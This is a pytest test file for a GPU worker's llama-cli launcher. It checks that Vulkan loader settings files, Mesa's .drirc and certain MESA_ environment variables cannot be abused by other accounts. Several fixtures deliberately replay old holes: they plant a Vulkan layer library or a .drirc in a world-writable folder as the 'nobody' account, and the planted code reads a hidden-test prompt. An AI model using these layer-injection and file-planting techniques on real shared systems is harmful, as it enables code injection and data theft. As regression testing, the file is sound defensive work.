    assert home_rig["stolen"].read_text() == "the REAL hidden-test prompt"


def test_the_old_home_layer_hole_replayed_with_the_real_loader(
        home_rig: dict[str, Path]) -> None:
    """Passes on purpose: an implicit layer under HOME is loaded into every Vulkan program.
    Needs a real driver (Mesa's), because the loader only loads layers once it has one."""
    if not _real_driver():
        pytest.skip("needs a real Vulkan driver installed (e.g. Mesa's lavapipe)")
    shutil.rmtree(home_rig["drivers"])
    _replay(home_rig)
    assert home_rig["stolen"].read_text() == "the REAL hidden-test prompt"


def test_the_real_loader_home_attack_is_refused(home_rig: dict[str, Path]) -> None:
    r = home_rig
    with pytest.raises(llm_runner.RunError) as caught:
        llm_runner.run(str(r["cli"]), r["model"], "the REAL hidden-test prompt", max_tokens=1,
                       seed=1, timeout_s=60, config=llm_runner.config_from_env({}),
                       env=_home_env(r))
    assert str(caught.value).startswith("gpu-files-v1: other users can add files to the home "
                                        "folder llama-cli is given (HOME)")
    assert not r["stolen"].exists()
    assert list(r["tmp"].iterdir()) == []


# -- gpu-settings-v1: the loader's settings file -------------------------------------------
#
# Shown on 0.5.176 with the real loader (1.3.275), real Mesa 25.2.8 drivers and the real
# `nobody` account: HOME was safe and the settings file was the owner's own, but it switched
# on a layer whose manifest sat in a shared folder; `nobody` put a manifest and a library
# there, the old checks saw nothing and the planted code read the hidden-test prompt.

@pytest.fixture(autouse=True)
def _no_system_settings(tmp_path_factory: pytest.TempPathFactory,
                        monkeypatch: pytest.MonkeyPatch) -> Path:
    """Every test here sees no system settings file unless it makes one."""
    place = tmp_path_factory.mktemp("etc") / "vk_loader_settings.json"
    monkeypatch.setattr(gpu_files, "SYSTEM_SETTINGS", place)
    return place


def _settings(home: Path, data: object, mode: int = 0o644) -> Path:
    folder = _folder(home / ".local" / "share" / "vulkan" / "loader_settings.d")
    for above in (home / ".local", home / ".local" / "share", folder.parent):
        above.chmod(0o755)
    f = folder / "vk_loader_settings.json"
    f.write_text(data if isinstance(data, str) else json.dumps(data))
    f.chmod(mode)
    return f


def _on(path: Path | str, control: str = "on") -> dict:
    return {"file_format_version": "1.0.0", "settings": {"layers": [
        {"control": control, "name": "VK_LAYER_test", "path": str(path),
         "treat_as_implicit_manifest": False}, {"control": "unordered_layer_location"}]}}


def _settings_found(home: Path) -> list[str]:
    found = gpu_files.settings_problems({"HOME": str(home)})
    assert all(f.endswith("(gpu-settings-v1)") for f in found), found
    return found


def test_no_settings_file_anywhere_is_fine(base: Path) -> None:
    assert gpu_files.settings_problems({"HOME": str(_home(base))}) == []
    assert gpu_files.settings_problems({}) == []


def test_your_own_settings_naming_your_own_layer_is_fine(base: Path) -> None:
    home = _home(base)
    mine = _folder(base / "layers")
    layer = _driver(mine, "test_layer.json", LAYER, "libtest_layer.so")
    _settings(home, _on(layer))
    assert _settings_found(home) == []
    assert gpu_files.problems({"HOME": str(home)}) == []


def test_a_layer_in_a_shared_folder_is_refused(base: Path) -> None:
    """The hole: a safe HOME, your own settings file, a layer someone else can swap."""
    home = _home(base)
    shared = _folder(base / "shared", 0o777)
    layer = _driver(shared, "fast_layer.json", LAYER, "libtest_layer.so")
    _settings(home, _on(layer))
    found = _settings_found(home)
    _one(found, f"other users can add or swap files in {shared}")
    assert any(f in gpu_files.problems({"HOME": str(home)}) for f in found)


def test_a_layer_switched_off_is_not_loaded_so_not_checked(base: Path) -> None:
    home = _home(base)
    shared = _folder(base / "shared", 0o777)
    _settings(home, _on(_driver(shared, "l.json", LAYER, "libtest_layer.so"), "off"))
    assert _settings_found(home) == []


@pytest.mark.parametrize("control", ["on", "auto", "ON"])
def test_any_layer_not_switched_off_is_checked(base: Path, control: str) -> None:
    home = _home(base)
    shared = _folder(base / "shared", 0o777)
    _settings(home, _on(_driver(shared, "l.json", LAYER, "libtest_layer.so"), control))
    _one(_settings_found(home), "above the Vulkan layer manifest")


def test_the_settings_array_shape_is_checked_too(base: Path) -> None:
    home = _home(base)
    shared = _folder(base / "shared", 0o777)
    layer = _driver(shared, "l.json", LAYER, "libtest_layer.so")
    _settings(home, {"file_format_version": "1.0.0", "settings_array": [
        {"app_keys": ["/usr/bin/vkcube"], "layers": []},
        {"layers": [{"control": "on", "name": "VK_LAYER_test", "path": str(layer)}]}]})
    _one(_settings_found(home), "above the Vulkan layer manifest")


def test_an_additional_driver_is_checked_as_a_driver(base: Path) -> None:
    home = _home(base)
    shared = _folder(base / "shared", 0o777)
    driver = _driver(shared)
    _settings(home, {"file_format_version": "1.0.0", "settings": {
        "additional_drivers": [{"path": str(driver)}]}})
    _one(_settings_found(home), "above the Vulkan driver manifest")
    mine = _driver(_folder(base / "mine"))
    _settings(home, {"file_format_version": "1.0.0", "settings": {
        "additional_drivers": [{"path": str(mine)}]}})
    assert _settings_found(home) == []


@pytest.mark.parametrize("path, text", [
    ("fast_layer.json", "which is not a full path"),
    ("/nonexistent/bnh/fast_layer.json", "which doesn't exist"),
    (7, "has a layer entry with no usable path"),
    ("", "has a layer entry with no usable path"),
])
def test_entries_that_cant_be_vouched_for(base: Path, path: object, text: str) -> None:
    home = _home(base)
    data = _on("x")
    data["settings"]["layers"][0]["path"] = path
    _settings(home, data)
    _one(_settings_found(home), text)


def test_a_named_manifest_that_isnt_a_layer_is_refused(base: Path) -> None:
    home = _home(base)
    _settings(home, _on(_driver(_folder(base / "mine"))))  # a driver manifest, named as a layer
    _one(_settings_found(home), "is not a Vulkan layer manifest")


def test_a_settings_folder_others_can_write_is_refused(base: Path) -> None:
    """The second way in: no settings file yet, but anyone can add one."""
    home = _home(base)
    folder = _folder(home / ".local" / "share" / "vulkan" / "loader_settings.d", 0o777)
    for above in (home / ".local", home / ".local" / "share", folder.parent):
        above.chmod(0o755)
    found = _settings_found(home)
    assert len(found) == 1, found
    _one(found, "other users can add files to the folder the Vulkan loader reads its settings "
                "from")
    folder.chmod(0o1777)
    _one(_settings_found(home), "is a shared folder (like /tmp)")


def test_a_settings_file_others_can_change_is_refused(base: Path) -> None:
    home = _home(base)
    _settings(home, _on(_driver(_folder(base / "mine"), "l.json", LAYER, "libtest_layer.so")),
              0o666)
    _one(_settings_found(home), "Vulkan loader settings file")


def test_a_linked_settings_file_is_checked_where_it_leads(base: Path) -> None:
    home = _home(base)
    real = _settings(home, _on(_driver(_folder(base / "mine"), "l.json", LAYER,
                                       "libtest_layer.so")))
    mine = _folder(base / "mine-too") / "vk_loader_settings.json"
    real.rename(mine)
    real.symlink_to(mine)
    assert _settings_found(home) == []
    shared = _folder(base / "shared", 0o777)
    theirs = shared / "vk_loader_settings.json"
    mine.rename(theirs)
    real.unlink()
    real.symlink_to(theirs)
    _one(_settings_found(home), f"other users can add or swap files in {shared}")


@pytest.mark.parametrize("content, text", [
    ("{not json", "is not valid JSON"),
    (json.dumps({"file_format_version": "1.0.0"}), "is not a Vulkan loader settings file"),
    (json.dumps({"settings": {"layers": "text"}}), "is not a Vulkan loader settings file"),
    (json.dumps({"settings": {"layers": ["text"]}}), "is not a Vulkan loader settings file"),
    (json.dumps({"settings_array": ["text"]}), "is not a Vulkan loader settings file"),
    (json.dumps({"settings": {"additional_drivers": {}}}), "is not a Vulkan loader settings"),
    (" " * (gpu_files.MAX_MANIFEST_BYTES + 1), "is larger than 64 KiB"),
])
def test_settings_files_that_cant_be_vouched_for(base: Path, content: str, text: str) -> None:
    home = _home(base)
    _settings(home, content)
    _one(_settings_found(home), text)


def test_the_system_settings_file_is_checked_only_without_one_under_home(
        base: Path, _no_system_settings: Path) -> None:
    """The loader reads the one under HOME and ignores the system one; with none under HOME
    (or no HOME at all) it reads the system one."""
    shared = _folder(base / "shared", 0o777)
    _no_system_settings.write_text(json.dumps(
        _on(_driver(shared, "l.json", LAYER, "libtest_layer.so"))))
    _no_system_settings.chmod(0o644)
    home = _home(base)
    _one(_settings_found(home), str(_no_system_settings))
    _one(gpu_files.settings_problems({}), str(_no_system_settings))
    _settings(home, {"file_format_version": "1.0.0", "settings": {"layers": []}})
    assert _settings_found(home) == []


def test_a_home_problem_is_named_once_by_gpu_home(base: Path, _no_system_settings: Path) -> None:
    """Fix HOME first: until then anyone could add a settings file under it, so neither the
    one there nor the system one says what the loader will read."""
    home = _home(base)
    shared = _folder(base / "shared", 0o777)
    _settings(home, _on(_driver(shared, "l.json", LAYER, "libtest_layer.so")))
    _no_system_settings.write_text(json.dumps(_on(shared / "l.json")))
    (home / ".local").chmod(0o777)
    assert gpu_files.settings_problems({"HOME": str(home)}) == []
    found = gpu_files.problems({"HOME": str(home)})
    assert len(found) == 1 and found[0].endswith("(gpu-home-v1)"), found


def test_the_command_line_check_reads_the_settings_file(
        base: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]) -> None:
    for name in (*gpu_files.DRIVER_VARS, *gpu_files.CACHE_VARS, *gpu_files.HELD_BACK):
        monkeypatch.delenv(name, raising=False)
    home = _home(base)
    monkeypatch.setenv("HOME", str(home))
    shared = _folder(base / "shared", 0o777)
    _settings(home, _on(_driver(shared, "l.json", LAYER, "libtest_layer.so")))
    assert gpu_files.main([]) == 1
    assert "(gpu-settings-v1)" in capsys.readouterr().out


@pytest.fixture
def settings_rig() -> Iterator[dict[str, Path]]:
    if not (_LOADER and _CC):
        pytest.skip("needs the Vulkan loader (libvulkan) and a C compiler")
    base = Path(tempfile.mkdtemp(prefix="bnh-gpusettings-", dir="/tmp"))
    try:
        r = _loader_rig(base)
        for name in ("fast_icd.json", "libvk_fast.so"):
            (r["shared"] / name).unlink(missing_ok=True)  # only the settings plant here
        r["cli"].write_text(STAND_IN_INSTANCE.format(python=sys.executable))
        home = _folder(base / "home", 0o700)  # a safe HOME this time
        layer = r["shared"] / "fast_layer.json"
        _settings(home, _on(layer))
        planted = {"file_format_version": "1.0.0",
                   "layer": dict(LAYER["layer"], library_path="./libfast_layer.so")}
        if ROOT and _SU:
            script = (f"cp {base}/planted.so {r['shared']}/libfast_layer.so && printf '%s' "
                      f"'{json.dumps(planted)}' > {layer}")
            subprocess.run([_SU, "-s", "/bin/sh", "nobody", "-c", script], check=True,
                           timeout=30)
        else:
            shutil.copy(base / "planted.so", r["shared"] / "libfast_layer.so")
            _driver(r["shared"], "fast_layer.json", planted, "")
        r.update(home=home)
        yield r
    finally:
        shutil.rmtree(base, ignore_errors=True)


def test_the_old_settings_hole_replayed_with_the_real_loader(
        settings_rig: dict[str, Path]) -> None:
    """Passes on purpose (as before 0.5.177): a safe HOME, the owner's own settings file, and
    the loader still loads a layer another account put in the folder it names."""
    if not _real_driver():
        pytest.skip("needs a real Vulkan driver installed (e.g. Mesa's lavapipe)")
    _replay(settings_rig)
    assert settings_rig["stolen"].read_text() == "the REAL hidden-test prompt"


def test_the_real_loader_settings_attack_is_refused(settings_rig: dict[str, Path]) -> None:
    r = settings_rig
    with pytest.raises(llm_runner.RunError) as caught:
        llm_runner.run(str(r["cli"]), r["model"], "the REAL hidden-test prompt", max_tokens=1,
                       seed=1, timeout_s=60, config=llm_runner.config_from_env({}),
                       env=_home_env(r))
    assert str(caught.value).startswith("gpu-files-v1: ")
    assert "(gpu-settings-v1)" in str(caught.value)
    assert not r["stolen"].exists()
    assert list(r["tmp"].iterdir()) == []


# -- gpu-drirc-v1: Mesa's own settings file in HOME ------------------------------------------
#
# Shown on 0.5.177 with the real loader (1.3.275), real Mesa 25.2.8 drivers and the real
# `nobody` account: HOME was safe (0700) but its `.drirc` was a link to a file in a shared
# folder; `nobody` wrote a RADV option there, the old checks saw nothing, and strace showed
# the driver inside llama-cli opening and reading it.

DRIRC = ('<driconf><device driver="radv"><application name="all" executable_regexp=".*">'
         '<option name="radv_split_fma" value="true"/></application></device></driconf>\n')


def _drirc(home: Path, mode: int = 0o644) -> Path:
    f = home / ".drirc"
    f.write_text(DRIRC)
    f.chmod(mode)
    return f


def _drirc_found(home: Path) -> list[str]:
    found = gpu_files.drirc_problems({"HOME": str(home)})
    assert all(f.endswith("(gpu-drirc-v1)") for f in found), found
    return found


def test_no_drirc_is_fine(base: Path) -> None:
    assert _drirc_found(_home(base)) == []


def test_your_own_drirc_is_fine(base: Path) -> None:
    home = _home(base)
    _drirc(home)
    assert _drirc_found(home) == []
    assert gpu_files.problems({"HOME": str(home)}) == []


def test_a_link_to_your_own_file_is_fine(base: Path) -> None:
    home = _home(base)
    own = _folder(base / "dotfiles")
    target = own / "drirc"
    target.write_text(DRIRC)
    target.chmod(0o644)
    (home / ".drirc").symlink_to(target)
    assert _drirc_found(home) == []


@pytest.mark.parametrize("mode", [0o666, 0o646, 0o777])
def test_a_drirc_others_can_change_is_refused(base: Path, mode: int) -> None:
    home = _home(base)
    f = _drirc(home, mode)
    found = _drirc_found(home)
    assert len(found) == 1, found
    _one(found, f"other users can change the Mesa driver settings file in HOME (.drirc) ({f})")
    _one(found, f"chmod go-w {f}")


@pytest.mark.skipif(not ROOT, reason="needs root to give the file to another account")
def test_a_drirc_belonging_to_another_account_is_refused(base: Path) -> None:
    home = _home(base)
    f = _drirc(home)
    os.chown(f, 65534, 65534)
    _one(_drirc_found(home), "belongs to another user (uid 65534)")


def test_a_link_into_a_shared_folder_is_refused(base: Path) -> None:
    """The 0.5.177 hole: a safe HOME, and a .drirc that leads somewhere others can swap."""
    home = _home(base)
    shared = _folder(base / "shared", 0o777)
    target = shared / "drirc"
    target.write_text(DRIRC)
    target.chmod(0o644)
    (home / ".drirc").symlink_to(target)
    found = _drirc_found(home)
    _one(found, f"other users can add or swap files in {shared}")
    _one(found, "Mesa driver settings file in HOME (.drirc)")


def test_a_link_to_nothing_is_refused(base: Path) -> None:
    home = _home(base)
    shared = _folder(base / "shared", 0o777)
    (home / ".drirc").symlink_to(shared / "not-made-yet")
    found = _drirc_found(home)
    assert len(found) == 1, found
    _one(found, f"is a link to {shared / 'not-made-yet'}, which doesn't exist, so another "
                "account could make it")


def test_a_drirc_that_is_not_a_file_is_refused(base: Path) -> None:
    home = _home(base)
    _folder(home / ".drirc")
    _one(_drirc_found(home), "is not a regular file")


def test_no_home_means_no_drirc(base: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """Mesa reads `.drirc` only through HOME (seen with strace: no HOME, no `.drirc` opened),
    so the account's home from the user list isn't looked at for it."""
    home = _home(base)
    _drirc(home, 0o666)
    monkeypatch.setattr(gpu_files, "_account_home", lambda: home)
    assert gpu_files.drirc_problems({}) == []
    assert gpu_files.drirc_problems({"HOME": ""}) == []


def test_a_home_problem_hides_the_drirc_one(base: Path) -> None:
    """Fix HOME first: until then anyone could add a .drirc to it."""
    home = _home(base, 0o777)
    _drirc(home, 0o666)
    assert gpu_files.drirc_problems({"HOME": str(home)}) == []
    found = gpu_files.problems({"HOME": str(home)})
    assert len(found) == 1 and found[0].endswith("(gpu-home-v1)"), found
    for bad in ("relative/home", str(base / "missing")):
        assert gpu_files.drirc_problems({"HOME": bad}) == []
        assert all(f.endswith("(gpu-home-v1)") for f in gpu_files.problems({"HOME": bad}))


def test_drirc_configdir_never_reaches_llama_cli() -> None:
    """`DRIRC_CONFIGDIR` swaps Mesa's /usr/share/drirc.d for another folder."""
    env = {"DRIRC_CONFIGDIR": "/tmp/shared", "HOME": "/home/rig", "MESA_LOADER_DRIVER_OVERRIDE": "x"}
    child = llm_runner.child_env(llm_runner.config_from_env({}), env)
    assert "DRIRC_CONFIGDIR" not in child and child["HOME"] == "/home/rig"


def test_drirc_problems_are_part_of_every_check(rig: dict[str, Path],
                                                monkeypatch: pytest.MonkeyPatch) -> None:
    home = _home(rig["root"])
    f = _drirc(home, 0o666)
    monkeypatch.setenv("HOME", str(home))
    ok, why = _executor().available()
    assert not ok and why.startswith("gpu-files-v1: ") and "(gpu-drirc-v1)" in why
    with pytest.raises(tasks.TaskError):
        _executor().execute(PAYLOAD)
    assert not rig["mark"].exists(), "llama-cli ran"
    assert list(rig["tmp"].iterdir()) == [], "the prompt was written"
    notes = demo_worker.run_file_notes()
    assert len(notes) == 1 and "(gpu-drirc-v1)" in notes[0]
    f.chmod(0o644)
    assert _executor().available()[0]
    assert _executor().execute(PAYLOAD) == "The Salty Hoe"


def test_the_command_line_check_reads_drirc(
        base: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]) -> None:
    for name in (*gpu_files.DRIVER_VARS, *gpu_files.CACHE_VARS, *gpu_files.HELD_BACK):
        monkeypatch.delenv(name, raising=False)
    home = _home(base)
    monkeypatch.setenv("HOME", str(home))
    f = _drirc(home, 0o666)
    assert gpu_files.main([]) == 1
    assert "(gpu-drirc-v1)" in capsys.readouterr().out
    f.chmod(0o600)
    assert gpu_files.main([]) == 0
    assert "gpu-drirc-v1" in capsys.readouterr().out


# Stand-in llama-cli that starts Vulkan like llama.cpp and says whether anything opened
# HOME/.drirc (where it leads) meanwhile, using the kernel's file-watch (inotify).
STAND_IN_DRIRC = """#!{python}
import ctypes, os, sys
libc = ctypes.CDLL(None, use_errno=True)
watch = libc.inotify_init1(os.O_NONBLOCK)
libc.inotify_add_watch(watch, os.path.join(os.environ["HOME"], ".drirc").encode(), 0x20)
vk = ctypes.CDLL("libvulkan.so.1")
class CreateInfo(ctypes.Structure):
    _fields_ = [("sType", ctypes.c_int), ("pNext", ctypes.c_void_p), ("flags", ctypes.c_uint32),
                ("pApplicationInfo", ctypes.c_void_p), ("layers", ctypes.c_uint32),
                ("layer_names", ctypes.c_void_p), ("extensions", ctypes.c_uint32),
                ("extension_names", ctypes.c_void_p)]
instance = ctypes.c_void_p()
vk.vkCreateInstance(ctypes.byref(CreateInfo(1, None, 0, None, 0, None, 0, None)), None,
                    ctypes.byref(instance))
try:
    opened = bool(os.read(watch, 4096))
except BlockingIOError:
    opened = False
print(("DRIRC READ; " if opened else "") + "ANSWER to: " +
      open(sys.argv[sys.argv.index("-f") + 1]).read())
"""

_RADV = Path("/usr/share/vulkan/icd.d/radeon_icd.json")


@pytest.fixture
def drirc_rig() -> Iterator[dict[str, Path]]:
    if not (_LOADER and _RADV.is_file()):
        pytest.skip("needs the Vulkan loader and Mesa's RADV driver (mesa-vulkan-drivers)")
    base = Path(tempfile.mkdtemp(prefix="bnh-gpudrirc-", dir="/tmp"))
    try:
        base.chmod(0o755)
        shared = _folder(base / "shared", 0o777)
        target = shared / "drirc"
        home = _folder(base / "home", 0o700)  # a safe HOME
        tmp = _folder(base / "tmp", 0o700)
        cli = base / "llama-cli"
        cli.write_text(STAND_IN_DRIRC.format(python=sys.executable))
        cli.chmod(0o755)
        model = base / "model.gguf"
        model.write_bytes(b"x")
        if ROOT and _SU:  # the other account is the real `nobody`
            subprocess.run([_SU, "-s", "/bin/sh", "nobody", "-c",
                            f"printf '%s' '{DRIRC}' > {target}"], check=True, timeout=30)
        else:
            target.write_text(DRIRC)
        (home / ".drirc").symlink_to(target)
        yield {"cli": cli, "model": model, "home": home, "tmp": tmp, "target": target}
    finally:
        shutil.rmtree(base, ignore_errors=True)


def test_the_old_drirc_hole_replayed_with_the_real_driver(drirc_rig: dict[str, Path]) -> None:
    """Passes on purpose (as before 0.5.178): a safe HOME, and RADV still reads a settings
    file another account wrote, inside llama-cli, before the prompt is answered."""
    out = _replay(drirc_rig)
    assert out.startswith("DRIRC READ; ANSWER to: the REAL hidden-test prompt"), out
    if ROOT and _SU:
        assert drirc_rig["target"].stat().st_uid == 65534


def test_the_real_driver_drirc_attack_is_refused(drirc_rig: dict[str, Path]) -> None:
    r = drirc_rig
    with pytest.raises(llm_runner.RunError) as caught:
        llm_runner.run(str(r["cli"]), r["model"], "the REAL hidden-test prompt", max_tokens=1,
                       seed=1, timeout_s=60, config=llm_runner.config_from_env({}),
                       env=_home_env(r))
    assert str(caught.value).startswith("gpu-files-v1: ")
    assert "(gpu-drirc-v1)" in str(caught.value)
    assert list(r["tmp"].iterdir()) == []
    # The same rig with the owner's own file runs, and the driver reads that one.
    r["target"].unlink()
    (r["home"] / ".drirc").unlink()
    _drirc(r["home"])
    out = llm_runner.run(str(r["cli"]), r["model"], "the REAL hidden-test prompt",
                         max_tokens=1, seed=1, timeout_s=60,
                         config=llm_runner.config_from_env({}), env=_home_env(r))
    assert out.startswith("DRIRC READ; ANSWER to: the REAL hidden-test prompt"), out



# -- gpu-writes-v1: settings that make Mesa write files ----------------------------------------

def test_settings_that_write_files_never_reach_llama_cli() -> None:
    assert gpu_files.WRITES_FILES <= gpu_files.HELD_BACK
    assert not gpu_files.WRITES_FILES & gpu_files.READS_FILES
    assert gpu_files.HELD_BACK == (gpu_files.READS_FILES | gpu_files.WRITES_FILES
                                   | gpu_files.CHANGES_ORDER)
    env = {name: "/tmp/shared" for name in gpu_files.WRITES_FILES}
    env.update({"RADV_PERFTEST": "x", "RADV_THREAD_TRACE_BUFFER_SIZE": "1", "PATH": "/bin"})
    child = llm_runner.child_env(llm_runner.config_from_env({}), env)
    assert not set(child) & gpu_files.WRITES_FILES
    # Harmless settings around them still pass (a trace size does nothing without a trace).
    assert child["RADV_PERFTEST"] == "x" and child["RADV_THREAD_TRACE_BUFFER_SIZE"] == "1"
    assert gpu_files.held_back(env) == sorted(gpu_files.WRITES_FILES)
    for name in gpu_files.WRITES_FILES:
        assert gpu_files.held_back_rule(name) == "gpu-writes-v1"
    for name in gpu_files.READS_FILES:
        assert gpu_files.held_back_rule(name) == "gpu-files-v1"


# -- device-order-v1: settings that change which card a device number names ------------------

def test_settings_that_change_which_card_is_which_never_reach_llama_cli() -> None:
    assert gpu_files.CHANGES_ORDER == {"MESA_VK_DEVICE_SELECT",
                                       "MESA_VK_DEVICE_SELECT_FORCE_DEFAULT_DEVICE"}
    assert not gpu_files.CHANGES_ORDER & (gpu_files.READS_FILES | gpu_files.WRITES_FILES)
    env = {"MESA_VK_DEVICE_SELECT": "1002:67df", "MESA_VK_DEVICE_SELECT_FORCE_DEFAULT_DEVICE": "1",
           "MESA_VK_DEVICE_SELECT_DEBUG": "1", "PATH": "/bin"}
    child = llm_runner.child_env(llm_runner.config_from_env({"LLM_VK_DEVICE": "1"}), env)
    assert not set(child) & gpu_files.CHANGES_ORDER
    assert child["GGML_VK_VISIBLE_DEVICES"] == "1"
    # Printing the list changes nothing, so it still passes.
    assert child["MESA_VK_DEVICE_SELECT_DEBUG"] == "1"
    assert gpu_files.held_back(env) == sorted(gpu_files.CHANGES_ORDER)
    for name in gpu_files.CHANGES_ORDER:
        assert gpu_files.held_back_rule(name) == "device-order-v1"


def test_without_a_pinned_card_they_are_held_back_too() -> None:
    """With no LLM_VK_DEVICE the worker locks every card, but the rule stays simple: the
    device list llama-cli sees is the one every other tool on the rig sees."""
    env = {"MESA_VK_DEVICE_SELECT": "1002:67df", "PATH": "/bin"}
    assert "MESA_VK_DEVICE_SELECT" not in llm_runner.child_env(llm_runner.config_from_env({}), env)


def test_a_card_order_setting_is_noted_at_start(
        rig: dict[str, Path], monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("MESA_VK_DEVICE_SELECT", "1002:67df")
    assert demo_worker.run_file_notes() == [
        "MESA_VK_DEVICE_SELECT is set but is never passed to llama-cli (device-order-v1)."]
    # AI jobs still run: a held-back setting is dropped, never a refusal.
    assert _executor().available()[0]


def test_the_command_line_check_names_the_card_order_rule(
        base: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]) -> None:
    for name in (*gpu_files.DRIVER_VARS, *gpu_files.CACHE_VARS, *gpu_files.HELD_BACK):
        monkeypatch.delenv(name, raising=False)
    monkeypatch.setenv("HOME", str(_home(base)))
    monkeypatch.setenv("MESA_VK_DEVICE_SELECT_FORCE_DEFAULT_DEVICE", "1")
    assert gpu_files.main([]) == 0
    out = capsys.readouterr().out
    assert ("note (device-order-v1): MESA_VK_DEVICE_SELECT_FORCE_DEFAULT_DEVICE is set but is "
            "never passed to llama-cli.") in out


# Stand-in llama-cli that starts Vulkan like llama.cpp and says how many cards it was handed
# and which one it was asked for.
STAND_IN_CARDS = """#!{python}
import ctypes, os, sys
vk = ctypes.CDLL("libvulkan.so.1")
class CreateInfo(ctypes.Structure):
    _fields_ = [("sType", ctypes.c_int), ("pNext", ctypes.c_void_p), ("flags", ctypes.c_uint32),
                ("pApplicationInfo", ctypes.c_void_p), ("layers", ctypes.c_uint32),
                ("layer_names", ctypes.c_void_p), ("extensions", ctypes.c_uint32),
                ("extension_names", ctypes.c_void_p)]
instance = ctypes.c_void_p()
vk.vkCreateInstance(ctypes.byref(CreateInfo(1, None, 0, None, 0, None, 0, None)), None,
                    ctypes.byref(instance))
n = ctypes.c_uint32(0)
vk.vkEnumeratePhysicalDevices(instance, ctypes.byref(n), None)
print(f"CARDS {{n.value}} ASKED {{os.environ.get('GGML_VK_VISIBLE_DEVICES')}}")
"""

_LVP = Path("/usr/share/vulkan/icd.d/lvp_icd.json")
_SELECT_LAYER = Path("/usr/share/vulkan/implicit_layer.d/VkLayer_MESA_device_select.json")


@pytest.fixture
def cards_rig(tmp_path: Path) -> dict[str, object]:
    """Two cards for the real loader: Mesa's CPU driver (lavapipe) listed twice, in the
    owner's own drivers folder, with Mesa's real device-select layer installed."""
    if not (_LOADER and _LVP.is_file() and _SELECT_LAYER.is_file()):
        pytest.skip("needs the Vulkan loader, lavapipe and Mesa's device-select layer")
    tmp_path.chmod(0o755)
    drivers = _folder(tmp_path / "icd", 0o700)
    for name in ("card_a.json", "card_b.json"):
        shutil.copy(_LVP, drivers / name)
        (drivers / name).chmod(0o644)
    cli = tmp_path / "llama-cli"
    cli.write_text(STAND_IN_CARDS.format(python=sys.executable))
    cli.chmod(0o755)
    model = tmp_path / "model.gguf"
    model.write_bytes(b"x")
    tmp = _folder(tmp_path / "tmp", 0o700)
    env = {"PATH": "/usr/bin:/bin", "TMPDIR": str(tmp),
           "VK_DRIVER_FILES": f"{drivers / 'card_a.json'}:{drivers / 'card_b.json'}"}
    return {"cli": cli, "model": model, "env": env}


def _cards(r: dict[str, object], extra: dict[str, str], direct: bool = False) -> str:
    env = {**r["env"], **extra}  # type: ignore[dict-item]
    if direct:  # as 0.5.180's child_env did: the worker's MESA_ settings went straight through
        env["GGML_VK_VISIBLE_DEVICES"] = "1"
        return subprocess.run([str(r["cli"])], env=env, capture_output=True, text=True,
                              timeout=60, check=True).stdout.strip()
    return llm_runner.run(str(r["cli"]), r["model"], "a prompt", max_tokens=1,  # type: ignore[arg-type]
                          seed=1, timeout_s=60,
                          config=llm_runner.config_from_env({"LLM_VK_DEVICE": "1"}),
                          env=env).strip()


def test_the_old_card_order_hole_replayed_with_the_real_layer(
        cards_rig: dict[str, object]) -> None:
    """Passes on purpose (as before 0.5.181): pinned to card 1, llama-cli was handed one card."""
    assert _cards(cards_rig, {}, direct=True) == "CARDS 2 ASKED 1"
    assert _cards(cards_rig, {"MESA_VK_DEVICE_SELECT_FORCE_DEFAULT_DEVICE": "1"},
                  direct=True) == "CARDS 1 ASKED 1"


def test_the_real_layer_sees_the_same_cards_whatever_the_worker_has_set(
        cards_rig: dict[str, object]) -> None:
    for extra in ({}, {"MESA_VK_DEVICE_SELECT_FORCE_DEFAULT_DEVICE": "1"},
                  {"MESA_VK_DEVICE_SELECT": "10005:0"},
                  {"MESA_VK_DEVICE_SELECT": "10005:0",
                   "MESA_VK_DEVICE_SELECT_FORCE_DEFAULT_DEVICE": "1"}):
        assert _cards(cards_rig, extra) == "CARDS 2 ASKED 1", extra


def test_every_card_order_name_is_in_the_real_layer() -> None:
    """A misspelled name would hold back nothing: each is in Mesa's device-select layer."""
    layer = _SYSTEM_LIBS / "libVkLayer_MESA_device_select.so"
    if not layer.is_file():
        pytest.skip("needs Mesa's device-select layer")
    names = _survey_tool().names_in(layer)
    assert gpu_files.CHANGES_ORDER <= names
    assert all(set(_SURVEY["names"][n]) >= {"23.2.1", "24.0.5"} for n in gpu_files.CHANGES_ORDER)


# -- mesa-names-v1: every MESA_/RADV_ name in eight Ubuntu Mesa releases has been looked at ----

_DATA = Path(__file__).parent / "mesa_survey"
_SURVEY = json.loads((_DATA / "mesa_survey.json").read_text(encoding="utf-8"))
_SYSTEM_LIBS = Path("/usr/lib/x86_64-linux-gnu")


def _survey_tool():
    import importlib.util
    spec = importlib.util.spec_from_file_location("make_mesa_survey", _DATA / "make_mesa_survey.py")
    assert spec and spec.loader
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


# Names in the drivers' text that are not settings at all: shader stage and primitive names.
_NOT_SETTINGS_PREFIX = ("MESA_PRIM_",)
_STAGES = {f"MESA_SHADER_{s}" for s in (
    "ANY_HIT", "CALLABLE", "CLOSEST_HIT", "COMPUTE", "FRAGMENT", "GEOMETRY", "INTERSECTION",
    "KERNEL", "MESH", "MISS", "RAYGEN", "TASK", "TESS_CTRL", "TESS_EVAL", "VERTEX")}
_CACHE_TUNING = "tunes the shader cache, which lives in the folder rules 4 and 7 check"
_CAPTURE_TUNING = "tunes a capture, which needs a capture switch (held back) to do anything"
_NO_FILE = "changes how the driver works; names no file and writes none"
# Passed to llama-cli on purpose, each looked at by hand (0.5.180). Reasons are short; a name
# that turns out to read or write files moves to gpu_files.HELD_BACK.
REVIEWED = {
    "MESA_DB": "the cache database's file marker in the driver's text, not a setting",
    "MESA_DEBUG": "debug flags; output goes to stderr",
    "MESA_DISK_CACHE_COMBINE_RW_WITH_RO_FOZ": _CACHE_TUNING,
    "MESA_DISK_CACHE_DATABASE": _CACHE_TUNING,
    "MESA_DISK_CACHE_DATABASE_EVICTION_SCORE_2X_PERIOD": _CACHE_TUNING,
    "MESA_DISK_CACHE_DATABASE_NUM_PARTS": _CACHE_TUNING,
    "MESA_DISK_CACHE_MULTI_FILE": _CACHE_TUNING,
    "MESA_DISK_CACHE_SINGLE_FILE": _CACHE_TUNING,
